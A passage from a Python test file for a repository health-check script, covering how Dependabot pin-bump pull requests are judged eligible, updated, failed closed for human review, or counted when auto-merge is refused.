                       "skipped_workflow_files", "skipped_failing_checks",
                       "skipped_pending_checks", "automerge_refused", "updated", "errors")})
    monkeypatch.setattr(hc, "triage_failed_runs", lambda **k: pytest.fail("ran"))
    monkeypatch.setattr(hc, "find_auto_merged_last_24h", lambda *a: pytest.fail("ran"))
    monkeypatch.setattr(hc.sys, "argv", ["hc", "--repo", "o/r", "--run-url", "u",
                                         "--dependabot-only"])
    hc.main()
    assert (tmp_path / "health-check-results.json").exists()


# -- PRs behind a strict base (infra-commons/meta#2014, 2026-12-16) ----------

_DEP, _ON_BASE = "1" * 40, "2" * 40


def _updated_bump(harness, base_status="behind", files=None, **merge):
    """The pin bump after "Update branch": Dependabot's commit, then a base merge."""
    commit = {**_commit(author="someone"),
              "parents": [{"sha": _DEP}, {"sha": _ON_BASE}], **merge}
    _pin_bump(harness, commits=[{**_commit(), "sha": _DEP}, commit], files=files)
    harness["api"]["repos/o/r/pulls/7"]["base"]["ref"] = "main"
    harness["api"][f"repos/o/r/compare/main...{_ON_BASE}"] = {"status": base_status}


@pytest.mark.parametrize("base_status", ["behind", "identical"])
def test_an_updated_branch_stays_eligible(dependabot_harness, base_status):
    """security#247-#251 all went NOT eligible the moment their branch was updated."""
    _updated_bump(dependabot_harness, base_status)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == [7]


@pytest.mark.parametrize("kwargs", [
    {"parents": [{"sha": "9" * 40}, {"sha": _ON_BASE}]},
    {"parents": [{"sha": _DEP}]},
    {"parents": [{"sha": _DEP}, {"sha": _ON_BASE}, {"sha": "3" * 40}]},
    {"parents": []},
    {"base_status": "diverged"},
    {"base_status": "ahead"},
    {"commit": {"verification": {"verified": False}}},
    {"committer": {"login": "someone"}},
    {"files": [{"filename": ".github/workflows/security.yml", "status": "modified",
                "patch": _PIN_PATCH},
               {"filename": "run.py", "status": "modified", "patch": "@@ -1 +1 @@\n-a\n+b"}]},
])
def test_any_other_added_commit_fails_closed(dependabot_harness, kwargs):
    """Not on top of Dependabot's commit, not a two-parent merge, a second parent off
    the base branch, unsigned, or any non-pin file in the final diff (a conflict
    resolved by hand can carry one): each leaves the PR for a human."""
    _updated_bump(dependabot_harness, **kwargs)
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []
    assert result["skipped_workflow_files"] == 1


def test_a_branch_with_no_dependabot_commit_first_is_refused(dependabot_harness):
    _pin_bump(dependabot_harness, commits=[
        {**_commit(author="someone"), "parents": [{"sha": ""}, {"sha": _ON_BASE}]}])
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []


_APP = {"GH_TOKEN": "app-installation-token"}


@pytest.fixture
def behind(dependabot_harness, monkeypatch):
    """Two clean bumps; `run(states)` returns the result and the update-branch calls."""
    _clean_bump(dependabot_harness)
    dependabot_harness["prs"].append({**dependabot_harness["prs"][0], "number": 11})
    dependabot_harness["pr_data"][11] = dependabot_harness["pr_data"][10]
    real, updates = hc._gh, []

    def fake_gh(*a, **k):
        if a[:3] == ("api", "-X", "PUT"):
            updates.append((a[3:], k.get("env")))
            return ""
        return real(*a, **k)

    def run(states, app=_APP, **kw):
        states = iter(states)
        capture = hc._gh_capture
        monkeypatch.setattr(hc, "_gh", fake_gh)
        monkeypatch.setattr(hc, "_gh_capture", lambda *a: (
            (0, next(states), "") if "mergeStateStatus" in a else capture(*a)))
        monkeypatch.setattr(hc, "_approver_env", lambda: app)
        monkeypatch.setattr(hc.time, "sleep", lambda s: None)
        return hc.triage_dependabot_prs("o/r", "u", **{
            "dry_run": False, "update_behind": True, **kw}), updates
    return run


def test_one_behind_pr_per_run_is_updated_as_the_app(behind, dependabot_harness):
    result, updates = behind(["UNKNOWN", "BEHIND"])
    assert updates == [(("repos/o/r/pulls/10/update-branch", "-f",
                         "expected_head_sha=" + "c" * 40), _APP)]
    assert dependabot_harness["merged"] == [10, 11]  # both armed, one updated
    assert result["updated"] == 1


def test_a_pr_that_is_not_behind_is_passed_over(behind):
    _, updates = behind(["BLOCKED", "BEHIND"])
    assert [u[0][0] for u in updates] == ["repos/o/r/pulls/11/update-branch"]


@pytest.mark.parametrize("kw", [{"dry_run": True}, {"app": None}, {"update_behind": False}])
def test_no_update_in_dry_run_without_the_app_or_outside_dependabot_only(behind, kw):
    result, updates = behind(["BEHIND"] * 2, **kw)
    assert updates == [] and result["updated"] == 0


def test_a_refused_auto_merge_is_counted(dependabot_harness, monkeypatch):
    """With the repo setting off the run read approved=5, errors=0 and merged nothing."""
    _clean_bump(dependabot_harness)
    real = hc._gh

    def refuse(*a, **k):
        if a[:2] == ("pr", "merge"):
            raise hc.subprocess.CalledProcessError(1, "gh", stderr="Auto merge is not allowed")
        return real(*a, **k)

    monkeypatch.setattr(hc, "_gh", refuse)
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert result["approved"] == 1 and result["automerge_refused"] == 1
